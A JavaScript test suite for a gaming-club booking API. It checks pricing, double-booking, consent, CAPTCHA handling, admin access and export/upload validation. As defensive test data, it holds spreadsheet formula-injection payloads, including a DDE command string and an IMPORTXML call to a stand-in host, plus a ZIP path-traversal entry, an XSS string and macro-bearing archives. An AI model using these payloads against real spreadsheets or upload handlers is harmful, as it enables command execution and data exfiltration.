import test from "node:test";
import assert from "node:assert/strict";
import { deflateRawSync } from "node:zlib";

import { derivePcToken, resetAuthRateLimitForTests } from "../functions/_lib/auth.js";
import {
  calculateBookingPrice,
  escapeSpreadsheetCell,
  bookingsToCsv,
  validateXlsxBuffer,
  verifyTurnstile,
} from "../functions/_lib/booking.js";
import * as bookFn from "../functions/api/book.js";
import * as adminBookingsFn from "../functions/api/admin/bookings.js";

function createBookingMockDb(options = {}) {
  const bookings = new Map();
  const audit = [];

  function makeStmt(sql) {
    let params = [];
    const stmt = {
      _isSelect: sql.trim().toUpperCase().startsWith("SELECT"),
      bind(...args) {
        params = args;
        return stmt;
      },
      async run() {
        if (options.failOnQuery) {
          throw new Error("D1_INTERNAL_SECRET_TABLE_ERROR");
        }
        const s = sql.trim();
        if (s.startsWith("CREATE TABLE") || s.startsWith("CREATE INDEX")) {
          return { success: true, meta: { changes: 0 } };
        }
        if (s.startsWith("INSERT INTO bookings")) {
          const [
            id,
            pcId,
            zone,
            startTs,
            endTs,
            durationMin,
            pricePln,
            customerName,
            contact,
            gdprConsentTs,
            ipHash,
            createdAt,
            updatedAt,
          ] = params;

          // Перевірка перетину [start_ts, end_ts) для активних статусів ('confirmed', 'pending')
          for (const existing of bookings.values()) {
            if (
              existing.pc_id === pcId &&
              (existing.status === "confirmed" || existing.status === "pending") &&
              existing.start_ts < endTs &&
              existing.end_ts > startTs
            ) {
              return { success: true, meta: { changes: 0 } };
            }
          }

          bookings.set(id, {
            id,
            pc_id: pcId,
            zone,
            start_ts: startTs,
            end_ts: endTs,
            duration_min: durationMin,
            price_pln: pricePln,
            status: "confirmed",
            customer_name: customerName,
            contact,
            gdpr_consent: 1,
            gdpr_consent_ts: gdprConsentTs,
            client_ip_hash: ipHash,
            created_at: createdAt,
            updated_at: updatedAt,
          });
          return { success: true, meta: { changes: 1 } };
        }
        if (s.startsWith("INSERT INTO booking_audit")) {
          if (s.includes("'created'")) {
            audit.push({
              id: audit.length + 1,
              booking_id: params[0],
              action: "created",
              actor: "public",
              meta_json: params[1],
              created_at: params[2],
            });
          } else if (s.includes("'export_csv'")) {
            audit.push({
              id: audit.length + 1,
              booking_id: "*",
              action: "export_csv",
              actor: "admin",
              meta_json: params[0],
              created_at: params[1],
            });
          } else if (s.includes("'cancelled'")) {
            audit.push({
              id: audit.length + 1,
              booking_id: params[0],
              action: "cancelled",
              actor: "admin",
              meta_json: params[1],
              created_at: params[2],
            });
          } else {
            throw new Error(`Unexpected audit INSERT SQL in mock DB: ${s}`);
          }
          return { success: true, meta: { changes: 1 } };
        }
        if (s.startsWith("UPDATE bookings SET status = 'cancelled'")) {
          const [updatedAt, id] = params;
          const row = bookings.get(id);
          if (!row) return { success: true, meta: { changes: 0 } };
          row.status = "cancelled";
          row.updated_at = updatedAt;
          return { success: true, meta: { changes: 1 } };
        }
        throw new Error(`Unexpected run SQL in mock DB: ${s}`);
      },
      async all() {
        if (options.failOnQuery) {
          throw new Error("D1_INTERNAL_SECRET_TABLE_ERROR");
        }
        const s = sql.trim();
        if (s.startsWith("SELECT id, status FROM bookings WHERE id = ?1")) {
          const row = bookings.get(params[0]);
          return { results: row ? [{ id: row.id, status: row.status }] : [] };
        }
        if (s.startsWith("SELECT id, pc_id, zone, start_ts")) {
          let rows = Array.from(bookings.values());
          let idx = 0;
          if (s.includes("status = ?")) {
            const st = params[idx++];
            rows = rows.filter((r) => r.status === st);
          }
          if (s.includes("pc_id = ?")) {
            const pc = params[idx++];
            rows = rows.filter((r) => r.pc_id === pc);
          }
          const limit = params[idx] ?? 200;
          rows.sort((a, b) => b.start_ts - a.start_ts || b.created_at - a.created_at);
          return { results: rows.slice(0, limit).map((r) => ({ ...r })) };
        }
        throw new Error(`Unexpected all SQL in mock DB: ${s}`);
      },
      async first() {
        const res = await stmt.all();
        return res.results?.[0] ?? null;
      },
    };
    return stmt;
  }

  return {
    _bookings: bookings,
    _audit: audit,
    prepare(sql) {
      return makeStmt(sql);
    },
    async batch(stmts) {
      const out = [];
      for (const s of stmts) {
        out.push(s._isSelect ? await s.all() : await s.run());
      }
      return out;
    },
  };
}

function makeTurnstileFetch(success = true, ok = true) {
  return async () => ({
    ok,
    async json() {
      return { success };
    },
  });
}

function futureSlotTs(offsetSec = 3600) {
  return Math.floor(Date.now() / 1000) + offsetSec;
}

function makeBookRequest(body, ip = "203.0.113.10") {
  return new Request("https://vade.example/api/book", {
    method: "POST",
    headers: {
      "Content-Type": "application/json",
      "CF-Connecting-IP": ip,
    },
    body: JSON.stringify(body),
  });
}

function baseEnv(db, overrides = {}) {
  return {
    DB: db,
    BOOKING_ENABLED: "true",
    TURNSTILE_SECRET_KEY: "test-turnstile-secret",
    TURNSTILE_FETCH: makeTurnstileFetch(true, true),
    ADMIN_TOKEN: "test-admin-token-123",
    VADE_TOKEN: "test-vade-token-456",
    BOOKING_ADMIN_TOKEN: "test-booking-admin-token-789",
    AGENT_TOKEN: "test-agent-token-000",
    AGENT_MASTER: "test-master-hmac",
    ...overrides,
  };
}

test("POST /api/book returns 503 when BOOKING_ENABLED !== 'true'", async () => {
  const db = createBookingMockDb({ failOnQuery: true });
  const req = makeBookRequest({ pcId: "pc-1" });

  const res = await bookFn.onRequestPost({
    request: req,
    env: baseEnv(db, { BOOKING_ENABLED: "false" }),
  });

  assert.equal(res.status, 503);
  assert.equal(res.headers.get("Cache-Control"), "no-store");
  const json = await res.json();
  assert.equal(json.ok, false);
  assert.equal(json.code, "booking_disabled");
  assert.ok(json.requestId);
});

test("POST /api/book ignores client-supplied price and computes server tariff", async () => {
  const db = createBookingMockDb();
  const startTs = futureSlotTs(7200);
  const expected = calculateBookingPrice("standard", 120, startTs);
  assert.equal(expected.ok, true);

  const res = await bookFn.onRequestPost({
    request: makeBookRequest({
      pcId: "pc-5",
      zone: "standard",
      startTs,
      durationMinutes: 120,
      customerName: "Olena Koval",
      contact: "+48 515 588 475",
      gdprConsent: true,
      turnstileToken: "valid-token",
      price: 0,
      totalPricePln: 1,
      hourlyRatePln: 0,
    }),
    env: baseEnv(db),
  });

  assert.equal(res.status, 201);
  assert.equal(res.headers.get("Cache-Control"), "no-store");
  const body = await res.json();
  assert.equal(body.ok, true);
  assert.equal(body.booking.totalPricePln, expected.totalPricePln);
  assert.notEqual(body.booking.totalPricePln, 0);
  assert.notEqual(body.booking.totalPricePln, 1);
  assert.equal(db._bookings.size, 1);
  assert.equal(db._audit.length, 1);
  assert.equal(db._audit[0].action, "created");
});

test("POST /api/book prevents double-booking overlap (409) and allows adjacent slots", async () => {
  const db = createBookingMockDb();
  const startTs = futureSlotTs(10800);
  const env = baseEnv(db);

  // 1) Перше бронювання [startTs, startTs + 7200)
  const first = await bookFn.onRequestPost({
    request: makeBookRequest({
      pcId: "pc-18",
      zone: "streamer",
      startTs,
      durationMinutes: 120,
      customerName: "Taras Shevchenko",
      contact: "@taras_gg",
      gdprConsent: true,
      turnstileToken: "valid-token",
    }),
    env,
  });
  assert.equal(first.status, 201);

  // 2) Перетин: початок через 1 годину після першого
  const overlap = await bookFn.onRequestPost({
    request: makeBookRequest({
      pcId: "pc-18",
      zone: "streamer",
      startTs: startTs + 3600,
      durationMinutes: 60,
      customerName: "Andrii Melnyk",
      contact: "andrii@example.com",
      gdprConsent: true,
      turnstileToken: "valid-token",
    }),
    env,
  });
  assert.equal(overlap.status, 409);
  assert.equal((await overlap.json()).code, "slot_conflict");

  // 3) Встик [startTs + 7200, startTs + 10800) дозволяється
  const adjacent = await bookFn.onRequestPost({
    request: makeBookRequest({
      pcId: "pc-18",
      zone: "streamer",
      startTs: startTs + 7200,
      durationMinutes: 60,
      customerName: "Andrii Melnyk",
      contact: "andrii@example.com",
      gdprConsent: true,
      turnstileToken: "valid-token",
    }),
    env,
  });
  assert.equal(adjacent.status, 201);
});

test("POST /api/book rejects missing or non-boolean gdprConsent (400)", async () => {
  const db = createBookingMockDb();
  const startTs = futureSlotTs(3600);
  const env = baseEnv(db);

  for (const gdprConsent of [undefined, false, "true", 1]) {
    const res = await bookFn.onRequestPost({
      request: makeBookRequest({
        pcId: "pc-2",
        zone: "standard",
        startTs,
        durationMinutes: 60,
        customerName: "Jan Nowak",
        contact: "jan@example.com",
        gdprConsent,
        turnstileToken: "valid-token",
      }),
      env,
    });
    assert.equal(res.status, 400);
    const json = await res.json();
    assert.equal(json.code, "gdpr_required");
  }
  assert.equal(db._bookings.size, 0);
});

test("Turnstile verification is fail-closed", async () => {
  // Немає секрету
  const noSecret = await verifyTurnstile("tok", "1.2.3.4", {}, makeTurnstileFetch(true, true));
  assert.equal(noSecret.ok, false);

  // Немає токена
  const noToken = await verifyTurnstile("", "1.2.3.4", { TURNSTILE_SECRET_KEY: "sec" }, makeTurnstileFetch(true, true));
  assert.equal(noToken.ok, false);

  // Невалідний токен від Cloudflare
  const failed = await verifyTurnstile("bad", "1.2.3.4", { TURNSTILE_SECRET_KEY: "sec" }, makeTurnstileFetch(false, true));
  assert.equal(failed.ok, false);

  // Мережева помилка
  const netErr = await verifyTurnstile(
    "tok",
    "1.2.3.4",
    { TURNSTILE_SECRET_KEY: "sec" },
    async () => {
      throw new Error("network down");
    }
  );
  assert.equal(netErr.ok, false);

  // Перевірка через POST /api/book без секрету
  const db = createBookingMockDb();
  const res = await bookFn.onRequestPost({
    request: makeBookRequest({
      pcId: "pc-3",
      zone: "standard",
      startTs: futureSlotTs(3600),
      durationMinutes: 60,
      customerName: "Piotr Kowalski",
      contact: "+48500100200",
      gdprConsent: true,
      turnstileToken: "valid-token",
    }),
    env: baseEnv(db, { TURNSTILE_SECRET_KEY: "" }),
  });
  assert.equal(res.status, 503);
  assert.equal(db._bookings.size, 0);
});

test("Admin /api/admin/bookings enforces role separation and supports GET/CSV/DELETE", async () => {
  resetAuthRateLimitForTests();
  const db = createBookingMockDb();
  const env = baseEnv(db);
  const startTs = futureSlotTs(7200);

  // Створюємо бронювання з потенційно небезпечним формульним іменем (імітація запису для тесту експорту)
  await bookFn.onRequestPost({
    request: makeBookRequest({
      pcId: "pc-7",
      zone: "standard",
      startTs,
      durationMinutes: 60,
      customerName: "=CMD|'/C calc'!A0",
      contact: "+48515588475",
      gdprConsent: true,
      turnstileToken: "valid-token",
    }),
    env,
  });

  const createdId = Array.from(db._bookings.keys())[0];
  assert.ok(createdId);

  // Анонімний запит -> 401
  const anonGet = await adminBookingsFn.onRequestGet({
    request: new Request("https://vade.example/api/admin/bookings"),
    env,
  });
  assert.equal(anonGet.status, 401);

  // AGENT_TOKEN -> 403
  const agentGet = await adminBookingsFn.onRequestGet({
    request: new Request("https://vade.example/api/admin/bookings", {
      headers: { Authorization: `Bearer ${env.AGENT_TOKEN}` },
    }),
    env,
  });
  assert.equal(agentGet.status, 403);

  // Per-PC HMAC токен -> 401
  const pcToken = await derivePcToken(env.AGENT_MASTER, "pc-7");
  const pcDel = await adminBookingsFn.onRequestDelete({
    request: new Request(`https://vade.example/api/admin/bookings?id=${createdId}`, {
      method: "DELETE",
      headers: { Authorization: `Bearer ${pcToken}` },
    }),
    env,
  });
  assert.equal(pcDel.status, 401);

  // ADMIN_TOKEN GET JSON -> 200
  const adminGet = await adminBookingsFn.onRequestGet({
    request: new Request("https://vade.example/api/admin/bookings", {
      headers: { Authorization: `Bearer ${env.ADMIN_TOKEN}` },
    }),
    env,
  });
  assert.equal(adminGet.status, 200);
  assert.equal(adminGet.headers.get("Cache-Control"), "no-store");
  const listJson = await adminGet.json();
  assert.equal(listJson.bookings.length, 1);

  // BOOKING_ADMIN_TOKEN GET CSV -> 200 + безпечні заголовки + формульний захист + аудит
  const csvRes = await adminBookingsFn.onRequestGet({
    request: new Request("https://vade.example/api/admin/bookings?format=csv", {
      headers: { Authorization: `Bearer ${env.BOOKING_ADMIN_TOKEN}` },
    }),
    env,
  });
  assert.equal(csvRes.status, 200);
  assert.equal(csvRes.headers.get("Content-Type"), "text/csv; charset=utf-8");
  assert.equal(csvRes.headers.get("Content-Disposition"), 'attachment; filename="vade-bookings.csv"');
  assert.equal(csvRes.headers.get("X-Content-Type-Options"), "nosniff");
  assert.equal(csvRes.headers.get("Cache-Control"), "no-store");
  const csvText = await csvRes.text();
  assert.ok(csvText.includes("'=CMD|'/C calc'!A0"));
  assert.ok(db._audit.some((a) => a.action === "export_csv"));

  // VADE_TOKEN DELETE -> 200 і скасування звільняє слот
  const delRes = await adminBookingsFn.onRequestDelete({
    request: new Request(`https://vade.example/api/admin/bookings?id=${createdId}`, {
      method: "DELETE",
      headers: { Authorization: `Bearer ${env.VADE_TOKEN}` },
    }),
    env,
  });
  assert.equal(delRes.status, 200);
  assert.equal(delRes.headers.get("Cache-Control"), "no-store");
  assert.equal(db._bookings.get(createdId).status, "cancelled");
  assert.ok(db._audit.some((a) => a.action === "cancelled" && a.booking_id === createdId));

  // Повторне бронювання того ж слоту після скасування успішне (201)
  const rebook = await bookFn.onRequestPost({
    request: makeBookRequest({
      pcId: "pc-7",
      zone: "standard",
      startTs,
      durationMinutes: 60,
      customerName: "Maria Ivanova",
      contact: "maria@example.com",
      gdprConsent: true,
      turnstileToken: "valid-token",
    }),
    env,
  });
  assert.equal(rebook.status, 201);
});

test("escapeSpreadsheetCell and bookingsToCsv neutralize formula injection payloads", () => {
  const payloads = [
    ["=CMD|'/C calc'!A0", "'=CMD|'/C calc'!A0"],
    ["+SUM(A1:A2)", "'+SUM(A1:A2)"],
    ["-1+1", "'-1+1"],
    ["@IMPORTXML(\"https://evil.test\",\"//a\")", "'@IMPORTXML(\"https://evil.test\",\"//a\")"],
    ["\t=1+1", "'\t=1+1"],
    ["\r=1+1", "'\r=1+1"],
    ["\n=1+1", "'\n=1+1"],
    ["   =2+2", "'   =2+2"],
    ["Normal Player", "Normal Player"],
    ["14", "14"],
  ];

  for (const [input, expected] of payloads) {
    assert.equal(escapeSpreadsheetCell(input), expected);
  }

  const csv = bookingsToCsv([
    {
      id: "bk-1",
      pc_id: "pc-1",
      zone: "standard",
      start_ts: 1700000000,
      end_ts: 1700003600,
      duration_min: 60,
      price_pln: 7,
      status: "confirmed",
      customer_name: "+SUM(1,2)",
      contact: "@IMPORTXML",
      gdpr_consent: 1,
      created_at: 1700000000,
    },
  ]);

  assert.ok(csv.includes("'+SUM(1,2)"));
  assert.ok(csv.includes("'@IMPORTXML"));
  assert.ok(csv.endsWith("\r\n"));
});

// Допоміжний генератор реального ZIP-буфера з Local File Headers, Central Directory та EOCD
function buildZipBuffer(entries) {
  const enc = new TextEncoder();
  const localParts = [];
  const cdParts = [];
  let offset = 0;

  for (const entry of entries) {
    const nameBytes = enc.encode(entry.name);
    const rawBytes = typeof entry.data === "string" ? enc.encode(entry.data) : entry.data;
    const method = entry.deflate ? 8 : 0;
    const compBytes = entry.deflate ? new Uint8Array(deflateRawSync(rawBytes)) : rawBytes;

    const lfh = new Uint8Array(30 + nameBytes.length);
    const ldv = new DataView(lfh.buffer);
    ldv.setUint32(0, 0x04034b50, true);
    ldv.setUint16(4, 20, true);
    ldv.setUint16(8, method, true);
    ldv.setUint32(18, compBytes.length, true);
    ldv.setUint32(22, rawBytes.length, true);
    ldv.setUint16(26, nameBytes.length, true);
    lfh.set(nameBytes, 30);

    const cdh = new Uint8Array(46 + nameBytes.length);
    const cdv = new DataView(cdh.buffer);
    cdv.setUint32(0, 0x02014b50, true);
    cdv.setUint16(4, 20, true);
    cdv.setUint16(6, 20, true);
    cdv.setUint16(10, method, true);
    cdv.setUint32(20, compBytes.length, true);
    cdv.setUint32(24, rawBytes.length, true);
    cdv.setUint16(28, nameBytes.length, true);
    cdv.setUint32(42, offset, true);
    cdh.set(nameBytes, 46);

    localParts.push(lfh, compBytes);
    cdParts.push(cdh);
    offset += lfh.length + compBytes.length;
  }

  const cdSize = cdParts.reduce((s, b) => s + b.length, 0);
  const eocd = new Uint8Array(22);
  const edv = new DataView(eocd.buffer);
  edv.setUint32(0, 0x06054b50, true);
  edv.setUint16(8, entries.length, true);
  edv.setUint16(10, entries.length, true);
  edv.setUint32(12, cdSize, true);
  edv.setUint32(16, offset, true);

  const totalLen = offset + cdSize + eocd.length;
  const out = new Uint8Array(totalLen);
  let cursor = 0;
  for (const part of [...localParts, ...cdParts, eocd]) {
    out.set(part, cursor);
    cursor += part.length;
  }
  return out;
}

test("BOOKING-01/03: canonical pcId prevents zone spoof and non-canonical double booking, slice tariff bills mixed boundary", async () => {
  const db = createBookingMockDb();
  const startTs = futureSlotTs(14400);
  const env = baseEnv(db);

  // Спроба забронювати Streamer ПК #18 із клієнтським zone: 'standard' має відхилятися (400 zone_mismatch)
  const spoofRes = await bookFn.onRequestPost({
    request: makeBookRequest({
      pcId: "pc-18",
      zone: "standard",
      startTs,
      durationMinutes: 60,
      customerName: "Attacker",
      contact: "+48500100200",
      gdprConsent: true,
      turnstileToken: "valid-token",
    }),
    env,
  });
  assert.equal(spoofRes.status, 400);
  assert.equal((await spoofRes.json()).code, "zone_mismatch");

  // Невідомий ПК відхиляється
  const unknownRes = await bookFn.onRequestPost({
    request: makeBookRequest({
      pcId: "pc-99",
      zone: "standard",
      startTs,
      durationMinutes: 60,
      customerName: "Attacker",
      contact: "+48500100200",
      gdprConsent: true,
      turnstileToken: "valid-token",
    }),
    env,
  });
  assert.equal(unknownRes.status, 400);
  assert.equal((await unknownRes.json()).code, "bad_pc_id");

  // Законне бронювання pc-18 без передачі zone визначає 'streamer' серверно
  const okRes = await bookFn.onRequestPost({
    request: makeBookRequest({
      pcId: "pc-18",
      startTs,
      durationMinutes: 60,
      customerName: "Real Player",
      contact: "player@example.com",
      gdprConsent: true,
      turnstileToken: "valid-token",
    }),
    env,
  });
  assert.equal(okRes.status, 201);
  const okBody = await okRes.json();
  assert.equal(okBody.booking.pcId, "pc-18");
  assert.equal(okBody.booking.zone, "streamer");

  // Спроба обійти double-booking через PC-18, pc18, vade:18, 18 дає 409 slot_conflict
  for (const alias of ["PC-18", "pc18", "vade:18", "18"]) {
    const dupRes = await bookFn.onRequestPost({
      request: makeBookRequest({
        pcId: alias,
        startTs,
        durationMinutes: 60,
        customerName: "Second Player",
        contact: "second@example.com",
        gdprConsent: true,
        turnstileToken: "valid-token",
      }),
      env,
    });
    assert.equal(dupRes.status, 409);
    assert.equal((await dupRes.json()).code, "slot_conflict");
  }

  // BOOKING-03: перетин четвер 23:30 -> п'ятниця 01:30 Europe/Warsaw (зимовий час CET +01:00)
  // 2026-11-26T22:30:00Z = Четвер 23:30 Warsaw; 120 хв = 1 слот Чт (3.5 PLN) + 3 слоти Пт (3 * 5 = 15 PLN) = 18.5 PLN
  const thu2330Warsaw = Math.floor(Date.parse("2026-11-26T22:30:00Z") / 1000);
  const mixedPrice = calculateBookingPrice("standard", 120, thu2330Warsaw);
  assert.equal(mixedPrice.ok, true);
  assert.equal(mixedPrice.tariffPeriod, "mixed");
  assert.equal(mixedPrice.totalPricePln, 18.5);
});

test("validateXlsxBuffer verifies ZIP Central Directory + DEFLATE and rejects OLE2 / HTML / EXE / macros / traversal", async () => {
  const enc = new TextEncoder();

  // Валідний OpenXML без стиснення і зі стисненням DEFLATE
  const validStore = buildZipBuffer([
    { name: "[Content_Types].xml", data: '<Types><Override ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/></Types>' },
    { name: "xl/workbook.xml", data: "<workbook/>" },
    { name: "xl/worksheets/sheet1.xml", data: "<worksheet/>" },
  ]);
  assert.equal((await validateXlsxBuffer(validStore)).ok, true);

  const validDeflate = buildZipBuffer([
    { name: "[Content_Types].xml", data: '<Types><Override ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/></Types>', deflate: true },
    { name: "xl/workbook.xml", data: "<workbook/>", deflate: true },
  ]);
  assert.equal((await validateXlsxBuffer(validDeflate)).ok, true);

  // Стиснутий [Content_Types].xml із sheet.macroEnabled відхиляється!
  const compressedXlsm = buildZipBuffer([
    { name: "[Content_Types].xml", data: '<Types><Override ContentType="application/vnd.ms-excel.sheet.macroEnabled.main+xml"/></Types>', deflate: true },
    { name: "xl/workbook.xml", data: "<workbook/>", deflate: true },
  ]);
  assert.equal((await validateXlsxBuffer(compressedXlsm)).code, "macros_rejected");

  // Excel 4.0 macrosheet (xl/macrosheets/sheet1.xml) відхиляється!
  const xlm = buildZipBuffer([
    { name: "[Content_Types].xml", data: "<Types/>" },
    { name: "xl/workbook.xml", data: "<workbook/>" },
    { name: "xl/macrosheets/sheet1.xml", data: "<macrosheet/>" },
  ]);
  assert.equal((await validateXlsxBuffer(xlm)).code, "macros_rejected");

  // ActiveX та vbaProject.bin відхиляються
  const activeX = buildZipBuffer([
    { name: "[Content_Types].xml", data: "<Types/>" },
    { name: "xl/workbook.xml", data: "<workbook/>" },
    { name: "xl/activeX/activeX1.xml", data: "<ocx/>" },
  ]);
  assert.equal((await validateXlsxBuffer(activeX)).code, "macros_rejected");

  const xlsmVba = buildZipBuffer([
    { name: "[Content_Types].xml", data: "<Types/>" },
    { name: "xl/workbook.xml", data: "<workbook/>" },
    { name: "xl/vbaProject.bin", data: "VBA" },
  ]);
  assert.equal((await validateXlsxBuffer(xlsmVba)).code, "macros_rejected");

  // Path traversal у ZIP entry відхиляється
  const traversal = buildZipBuffer([
    { name: "[Content_Types].xml", data: "<Types/>" },
    { name: "../evil.xml", data: "<x/>" },
  ]);
  assert.equal((await validateXlsxBuffer(traversal)).code, "path_traversal");

  // OLE2 (.xls) D0 CF 11 E0 відхиляється
  const ole2 = new Uint8Array(64);
  ole2.set([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1], 0);
  assert.equal((await validateXlsxBuffer(ole2)).code, "ole2_rejected");

  // HTML та EXE відхиляються
  assert.equal((await validateXlsxBuffer(enc.encode("<!DOCTYPE html><html><body><script>alert(1)</script></body></html>"))).ok, false);
  const exe = new Uint8Array(64);
  exe.set([0x4d, 0x5a, 0x90, 0x00], 0);
  assert.equal((await validateXlsxBuffer(exe)).code, "executable_rejected");

  // Валідний ZIP без xl/workbook.xml відхиляється
  const plainZip = buildZipBuffer([
    { name: "random.txt", data: "hello" },
    { name: "other.txt", data: "world" },
  ]);
  assert.equal((await validateXlsxBuffer(plainZip)).code, "missing_xlsx_entries");
});

test("D1 failures do not leak internal database details in responses", async () => {
  const failingDb = createBookingMockDb({ failOnQuery: true });
  const env = baseEnv(failingDb);

  const bookRes = await bookFn.onRequestPost({
    request: makeBookRequest({
      pcId: "pc-1",
      zone: "standard",
      startTs: futureSlotTs(3600),
      durationMinutes: 60,
      customerName: "Test User",
      contact: "test@example.com",
      gdprConsent: true,
      turnstileToken: "valid-token",
    }),
    env,
  });
  assert.equal(bookRes.status, 503);
  const bookText = await bookRes.text();
  assert.equal(bookText.includes("D1_INTERNAL_SECRET_TABLE_ERROR"), false);

  const adminRes = await adminBookingsFn.onRequestGet({
    request: new Request("https://vade.example/api/admin/bookings", {
      headers: { Authorization: `Bearer ${env.ADMIN_TOKEN}` },
    }),
    env,
  });
  assert.equal(adminRes.status, 503);
  const adminText = await adminRes.text();
  assert.equal(adminText.includes("D1_INTERNAL_SECRET_TABLE_ERROR"), false);
});
